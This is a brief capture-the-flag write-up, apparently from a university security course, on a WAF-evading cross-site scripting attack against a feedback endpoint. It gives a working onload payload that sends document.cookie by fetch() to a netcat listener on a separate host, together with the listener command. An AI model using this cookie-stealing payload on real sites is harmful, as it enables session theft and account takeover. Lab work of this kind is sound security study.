# Challenge `Give me more than a simple WAF` writeup

- Vulnerability: Cross-Site Scripting (XSS)
- Where: `/submit_feedback` endpoint
- Impact: Allows an attacker to steal cookies by injecting malicious JavaScript code
- NOTE: This attack is just like the previous one. It just avoids using `<script>` tags by using an event handler like `onload`.

## Steps to reproduce

1. ssh into *nexus.rnl.tecnico.ulisboa.pt*
2. ``nc -vv -l -p 37233``
3. Insert the following html code in the *Link* field
```html
http://ssof2425.challenges.pedroadao.me:23252/?search=<body onload="fetch('http://nexus.rnl.tecnico.ulisboa.pt:37233/', {method: 'POST', body: document.cookie})">
```
4. Click *Submit*
5. The cookie will be displayed in the terminal in the ssh session
